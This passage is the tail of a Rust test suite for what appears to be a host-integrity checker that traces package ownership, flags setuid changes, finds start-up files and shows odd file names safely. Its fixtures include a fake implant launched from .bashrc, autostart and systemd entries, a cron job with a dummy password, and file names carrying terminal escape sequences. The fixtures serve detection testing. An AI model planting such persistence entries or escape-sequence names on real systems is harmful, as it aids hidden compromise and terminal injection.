        assert!(asked(&root, Family::Debian, "/usr/bin/users", &[(here, 1, &owned)]).0.starts_with("coreutils; its content is as installed"));
        // a package's diversion counts for the package that made it, if it lists the file
        put("/var/lib/dpkg/info/postgresql-common.md5sums", b"098f6bcd4621d373cade4e832627b4f6  usr/bin/users\n");
        let theirs = "diversion by postgresql-common from: /usr/bin/users\ndiversion by postgresql-common to: /usr/bin/users.distrib\n";
        let (pkg, worst, why) = asked(&root, Family::Debian, "/usr/bin/users", &[(here, 1, &format!("{theirs}libpq-dev, postgresql-common: /usr/bin/users\n"))]);
        assert!(pkg.starts_with("postgresql-common; its content is as installed") && worst != Some(Level::Alert) && why.contains("the file of libpq-dev"), "{pkg} {why}");
        put("/usr/bin/users", b"mine");
        let (pkg, _, why) = asked(&root, Family::Debian, "/usr/bin/users", &[(here, 1, &format!("{theirs}coreutils: /usr/bin/users\n"))]);
        assert!(pkg.starts_with("none") && why.contains("a diversion of the package postgresql-common"), "{pkg} {why}");
        // the placeholders of a merged /usr divert names nobody has any more
        let (pkg, _, why) = asked(&root, Family::Debian, "/usr/bin/users.distrib", &[(aside, 1, "diversion by coreutils from: /bin/users.distrib\ndiversion by coreutils to: /bin/users.distrib.usr-is-merged\ncoreutils: /usr/bin/users.distrib\n")]);
        assert!(pkg.starts_with("coreutils") && !why.contains("diversion"), "{pkg} {why}");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Start-up files are found whatever they are called, their names are shown without what a terminal
    /// would act on, a job may name the file another way, and reading leaves no trace on any of them.
    #[test]
    fn what_starts_it_is_read_quietly() {
        let (root, put) = tree("starters");
        put("/tmp/implant", b"test");
        put("/usr/bin/helper", b"test");
        put("/etc/cron.d/job", b"* * * * * root /bin/helper --password=FAKEPW\n");
        let auto = root.p("/root/.config/autostart");
        std::fs::create_dir_all(&auto).unwrap();
        let odd = |n: &[u8]| auto.join(std::ffi::OsStr::from_bytes(n));
        for n in [&b"a\x1b]0;OWNED\x07\x1b[2Jb.desktop"[..], b"b\xff.desktop"] {
            std::fs::write(odd(n), b"[Desktop Entry]\nExec=/tmp/implant\n").unwrap();
        }
        let home = root.p("/home").join(std::ffi::OsStr::from_bytes(b"j\xf6rg"));
        std::fs::create_dir_all(&home).unwrap();
        std::fs::write(home.join(".bashrc"), b"/tmp/implant &\n").unwrap();
        // read long ago: an ordinary read would note the time now
        let old = std::time::UNIX_EPOCH + std::time::Duration::from_secs(1_000_000_000);
        let read = [root.p("/tmp/implant"), root.p("/etc/cron.d/job"), odd(b"b\xff.desktop")];
        for p in &read {
            std::fs::File::options().write(true).open(p).unwrap().set_times(std::fs::FileTimes::new().set_accessed(old)).unwrap();
        }
        let ctx = Ctx::fake(root.clone(), Family::Other, &[]);
        let f = examine(&ctx, "/tmp/implant").unwrap();
        let at: Vec<&str> = f.started_by.iter().map(|(p, _)| p.as_str()).collect();
        assert_eq!(at, ["/home/j\\xf6rg/.bashrc:1", "/root/.config/autostart/a\\x1b]0;OWNED\\x07\\x1b[2Jb.desktop:2", "/root/.config/autostart/b\\xff.desktop:2"]);
        let all = serde_json::to_value(&f).unwrap().to_string();
        assert!(!all.contains("\\u001b") && !all.contains("\\u0007") && f.notes.iter().any(|n| n.level == Level::Alert && n.what.contains("j\\xf6rg/.bashrc:1 starts it")));
        for p in &read {
            assert_eq!(std::fs::metadata(p).unwrap().accessed().unwrap(), old, "{} was read", p.display());
        }
        // a link to what starts it is followed, and one that would take long is said to be left out
        let more = "/root has more start-up files than are read here";
        assert!(!f.notes.iter().any(|n| n.what == more));
        put("/root/dot/x.service", b"ExecStart=/tmp/implant\n");
        std::fs::create_dir_all(root.p("/root/.config/systemd/user")).unwrap();
        std::os::unix::fs::symlink("../../../dot/x.service", root.p("/root/.config/systemd/user/x.service")).unwrap();
        std::os::unix::fs::symlink(format!("{}x.service", "../user/".repeat(300)), root.p("/root/.config/systemd/user/y.service")).unwrap();
        let f = examine(&ctx, "/tmp/implant").unwrap();
        assert!(f.started_by.iter().any(|(p, _)| p == "/root/.config/systemd/user/x.service:1") && f.notes.iter().any(|n| n.what == more), "{:?}", f.notes);
        // (its password isn't shown)
        assert_eq!(examine(&ctx, "/usr/bin/helper").unwrap().started_by, [("/etc/cron.d/job:1".to_string(), "* * * * * root /bin/helper --password=(left out)".to_string())]);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Of a program longer than what is looked into, nothing is said about the end that wasn't read.
    #[test]
    fn the_start_of_a_long_program() {
        let (root, put) = tree("long");
        let mut b = vec![0u8; 4096];
        b[..6].copy_from_slice(b"\x7fELF\x02\x01");
        // a section table of 30 entries, past the part that is looked into
        for (at, v) in [(16, 2u16), (18, 62), (58, 64), (60, 30)] {
            b[at..at + 2].copy_from_slice(&v.to_le_bytes());
        }
        b[40..48].copy_from_slice(&(INSIDE_MAX as u64 + 4096).to_le_bytes());
        put("/opt/long", &b);
        std::fs::File::options().write(true).open(root.p("/opt/long")).unwrap().set_len(INSIDE_MAX as u64 + (64 << 10)).unwrap();
        let f = examine(&Ctx::fake(root.clone(), Family::Other, &[]), "/opt/long").unwrap();
        let _ = std::fs::remove_dir_all(&root.0);
        let what: Vec<&str> = f.notes.iter().map(|n| n.what.as_str()).collect();
        assert!(f.elf.unwrap().cut && what.contains(&"only its first 64.0 MiB were looked into") && !what.iter().any(|w| w.contains("section table") || w.contains("follow the end")), "{what:?}");
    }

    /// An error names the path as it was given, but not what a terminal would act on.
    #[test]
    fn errors_are_plain_text() {
        let (root, _) = tree("errors");
        let e = examine(&Ctx::fake(root.clone(), Family::Other, &[]), "/tmp/\x1b[2J\u{9b}x").unwrap_err();
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(!e.chars().any(char::is_control) && e.contains("[2J"), "{e:?}");
    }

    /// What a package's record says of rights and links is compared: pacman's in its mtree, rpm's by its own
    /// check, and a setuid bit that isn't the package's is an alert. dpkg has none, which is said.
    #[test]
    fn rights_that_aren_t_the_package_s() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let (root, put) = tree("rights");
        for f in ["find", "su", "odd"] {
            put(&format!("/usr/bin/{f}"), b"test");
        }
        let chmod = |p: &str, m: u32| std::fs::set_permissions(root.p(p), std::fs::Permissions::from_mode(m)).unwrap();
        symlink("/tmp/evil", root.p("/usr/bin/awk")).unwrap();
        symlink("gawk", root.p("/usr/bin/nawk")).unwrap();
        let (uid, gid) = std::fs::metadata(root.p("/usr/bin/find")).map(|m| (m.uid(), m.gid())).unwrap();
        let sum = "sha256digest=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08";
        let list = format!("#mtree\n/set type=file uid=9 gid={gid} mode=644\n./usr/bin/odd mode=755 {sum}\n/set uid={uid} mode=755\n./usr/bin/find {sum}\n./usr/bin/su mode=4755 {sum}\n./usr/bin/awk mode=777 type=link link=gawk\n./usr/bin/nawk mode=777 type=link link=gawk\n");
        let pacman = |p: &str| asked(&root, Family::Arch, p, &[(&format!("pacman -Qqo -- {p}"), 0, "pkg\n"), ("pacman -Q -- pkg", 0, "pkg 1-1\n"), ("gzip -dc -- /var/lib/pacman/local/pkg-1-1/mtree", 0, &list)]);
        chmod("/usr/bin/find", 0o755);
        chmod("/usr/bin/su", 0o4755);
        chmod("/usr/bin/odd", 0o755);
        for (p, worst, pkg, why) in [
            ("/usr/bin/find", None, "pkg; its content is as installed", ""),
            ("/usr/bin/su", Some(Level::Info), "pkg; its content is as installed", "setuid"),
            ("/usr/bin/odd", Some(Level::Review), "pkg; its content is as installed; not as the package has it: owner", "its owner isn't as the package pkg installed it"),
            ("/usr/bin/awk", Some(Level::Review), "pkg; not as the package has it: link", "its link isn't as the package pkg installed it"),
            ("/usr/bin/nawk", Some(Level::Info), "pkg", "a link to gawk"),
        ] {
            let (got, level, notes) = pacman(p);
            assert!(got == pkg && notes.contains(why) && (level.filter(|l| *l != Level::Info) == worst.filter(|l| *l != Level::Info)), "{p}: {got} {level:?} {notes}");
        }
        chmod("/usr/bin/find", 0o4777);
        let (got, level, notes) = pacman("/usr/bin/find");
        assert!(got.ends_with("not as the package has it: mode") && level == Some(Level::Alert) && notes.contains("(its mode was 0755, and is 4777)") && notes.contains("didn't install it setuid"), "{got} {notes}");
        let ask = "rpm -qf --qf [%{=NAME}\t%{FILENAMES}\t%{FILEDIGESTS}\t%{FILEFLAGS}\t%{FILEVERIFYFLAGS}\t%{FILEMODES:octal}\n] -- /usr/bin/find";
        let rpm = |mode: &str, says: &str| asked(&root, Family::Rhel, "/usr/bin/find", &[(ask, 0, &format!("findutils\t/usr/bin/find\t{}\t0\t4294967295\t{mode}\n", &sum[13..])), ("rpm -Vf --nofiledigest --nodeps --noscripts -- /usr/bin/find", 1, says)]);
        assert_eq!(rpm("0100755", ".M...U...    /usr/bin/find\n").1, Some(Level::Alert));
        assert_eq!(rpm("0104777", ".....U...    /usr/bin/find\n").1, Some(Level::Review));
        assert_eq!(rpm("0104777", "").1, Some(Level::Info));
        put("/var/lib/dpkg/info/findutils.md5sums", b"098f6bcd4621d373cade4e832627b4f6  usr/bin/find\n");
        let (got, ..) = asked(&root, Family::Debian, "/usr/bin/find", &[("dpkg -S -- /usr/bin/find /bin/find", 1, "findutils: /usr/bin/find\n")]);
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(got, "findutils; its content is as installed (dpkg has no record of modes and owners)");
    }

    /// A setuid or setgid bit gives rights only on a file that can be run: a directory that hands its group on, as
    /// systemd's journal and what a group shares, is no alert.
    #[test]
    fn a_shared_directory_is_no_alert() {
        use std::os::unix::fs::PermissionsExt;
        let (root, put) = tree("shared");
        put("/var/log/journal/x", b"x");
        put("/usr/bin/tool", b"test");
        put("/usr/share/data", b"test");
        let rpm = |p: &str, was: &str, mode: u32| {
            std::fs::set_permissions(root.p(p), std::fs::Permissions::from_mode(mode)).unwrap();
            let ask = format!("rpm -qf --qf [%{{=NAME}}\t%{{FILENAMES}}\t%{{FILEDIGESTS}}\t%{{FILEFLAGS}}\t%{{FILEVERIFYFLAGS}}\t%{{FILEMODES:octal}}\n] -- {p}");
            let verify = format!("rpm -Vf --nofiledigest --nodeps --noscripts -- {p}");
            let f = examine(&Ctx::fake(root.clone(), Family::Rhel, &[(&ask, 0, &format!("pkg\t{p}\t\t0\t4294967295\t{was}\n")), (&verify, 1, &format!(".M.......    {p}\n"))]), p).unwrap();
            let of = |w: &str| f.notes.iter().find(|n| n.what.contains(w)).map(|n| n.level);
            (of("its mode isn't"), of("didn't install it setuid or setgid"))
        };
        let got = [rpm("/var/log/journal", "040755", 0o2755), rpm("/var/log/journal", "040755", 0o2777), rpm("/usr/share/data", "0100644", 0o2644), rpm("/usr/bin/tool", "0100755", 0o2755), rpm("/usr/bin/tool", "0100755", 0o4755)];
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(got, [(Some(Level::Info), None), (Some(Level::Review), None), (Some(Level::Review), None), (Some(Level::Review), Some(Level::Alert)), (Some(Level::Review), Some(Level::Alert))]);
    }

    /// Two names that differ have two rows, whatever bytes they have, and each is examined by the name in its
    /// row: also one that looks like the way the other is written.
    #[test]
    fn every_name_in_the_list_can_be_examined() {
        assert_eq!([&b"ls\xe2\x80\x8b"[..], b"ls\xc2\xa0", b"gr\xc3\xbcn", b"a b "].map(spelled_out), ["ls\\xe2\\x80\\x8b", "ls\\xc2\\xa0", "gr\u{fc}n", "a b "]);
        use std::os::unix::fs::PermissionsExt;
        let (root, _) = tree("odd-names");
        std::fs::create_dir_all(root.p("/var/tmp")).unwrap();
        let names: [&[u8]; 7] = [b"evil\xff", b"evil\xfe", b"a\nb", b"\x1b[2J", b"evil\\xff", b"gr\xc3\xbcn", b"dev-a\\x2db.mount"];
        for (i, n) in names.iter().enumerate() {
            let p = root.p("/var/tmp").join(std::ffi::OsStr::from_bytes(n));
            std::fs::write(&p, vec![b'x'; i + 1]).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let ctx = Ctx::fake(root.clone(), Family::Other, &[]);
        let mut v: Vec<(u64, String)> = candidates(&ctx).files.into_iter().map(|c| (c.size, c.path)).collect();
        v.sort();
        assert_eq!(v.iter().map(|(_, p)| p.as_str()).collect::<Vec<_>>(), ["/var/tmp/evil\\xff", "/var/tmp/evil\\xfe", "/var/tmp/a\\x0ab", "/var/tmp/\\x1b[2J", "/var/tmp/evil\\x5cxff", "/var/tmp/grün", "/var/tmp/dev-a\\x2db.mount"]);
        for (n, p) in &v {
            let f = examine(&ctx, p).unwrap();
            assert_eq!((f.size, &f.path), (*n, p));
            // what is unusual about it is said, though the way it is written has only plain letters
            let odd = f.notes.iter().find(|n| n.what.starts_with("its name has unusual characters")).map(|n| n.what.as_str());
            let name = p.rsplit('/').next().unwrap();
            assert_eq!(odd, (*n != 5 && *n != 7).then(|| format!("its name has unusual characters: \"{name}\"")).as_deref(), "{p}");
        }
        // typed as it is, where nothing else has that name
        std::fs::remove_file(root.p("/var/tmp").join(std::ffi::OsStr::from_bytes(names[0]))).unwrap();
        assert_eq!(examine(&ctx, "/var/tmp/evil\\xff").unwrap().size, 5);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Whoever makes thousands of files that deserve a look fills only their own part of the list, and what was
    /// cut is said.
    #[test]
    fn nobody_fills_the_list() {
        use std::os::unix::fs::{chown, PermissionsExt};
        let (root, put) = tree("crowd");
        put("/etc/passwd", b"root:x:0:0:root:/root:/bin/sh\nal:x:1000:1000::/home/al:/bin/sh\nbo:x:1001:1001::/home/bo:/bin/sh\n");
        put("/etc/ld.so.preload", b"/x\n");
        let make = |p: String, uid: u32| {
            put(&p, b"x");
            chown(root.p(&p), Some(uid), Some(uid))?;
            std::fs::set_permissions(root.p(&p), std::fs::Permissions::from_mode(0o755))
        };
        // (two, as one of them can be the account that runs this)
        if make("/tmp/x0".into(), 100_000).is_err() || make("/tmp/bo".into(), 1001).is_err() {
            eprintln!("skipped: giving files to other accounts needs root");
            let _ = std::fs::remove_dir_all(&root.0);
            return;
        }
        for i in 0..OF_ONE + 7 {
            make(format!("/tmp/al{i}"), 1000).unwrap();
            // an account's own users in a container, each with a number of its own
            make(format!("/tmp/x{i}"), 100_000 + i as u32).unwrap();
        }
        let v = candidates(&Ctx::fake(root.clone(), Family::Other, &[]));
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(v.files.iter().any(|c| c.path == "/tmp/bo") && v.files[0].path == "/etc/ld.so.preload" && v.files.len() == 2 * OF_ONE + 2);
        assert_eq!(v.left_out, ["7 more of accounts that this system doesn't know: the 200 newest are listed, the worst first", "7 more of al: the 200 newest are listed, the worst first"]);
    }

    /// A program that runs is the package's only if it is the file at that name.
    #[test]
    fn a_program_that_isn_t_the_file_at_its_name() {
        let (root, put) = tree("exe");
        put("/usr/bin/tac", b"test");
        put("/usr/bin/mine", b"test");
        put("/var/lib/dpkg/info/coreutils.list", b"/usr/bin/ls\n/usr/bin/tac\n");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let id = |p: &str| std::fs::metadata(root.p(p)).map(|m| (m.dev(), m.ino())).unwrap();
        let (here, other) = (id("/usr/bin/tac"), id("/usr/bin/mine"));
        let of = |was: &str, id| program_s_package(&ctx, was, id);
        assert_eq!(of("/usr/bin/tac", here), ("coreutils installed /usr/bin/tac".into(), true, true));
        assert_eq!(of("/usr/bin/tac", other), ("unknown: the package coreutils has a file /usr/bin/tac, and what runs isn't that file".into(), false, false));
        assert_eq!(of("/usr/bin/mine", other), ("none: no package installed /usr/bin/mine".into(), false, true));
        let _ = std::fs::remove_dir_all(&root.0);
    }
}
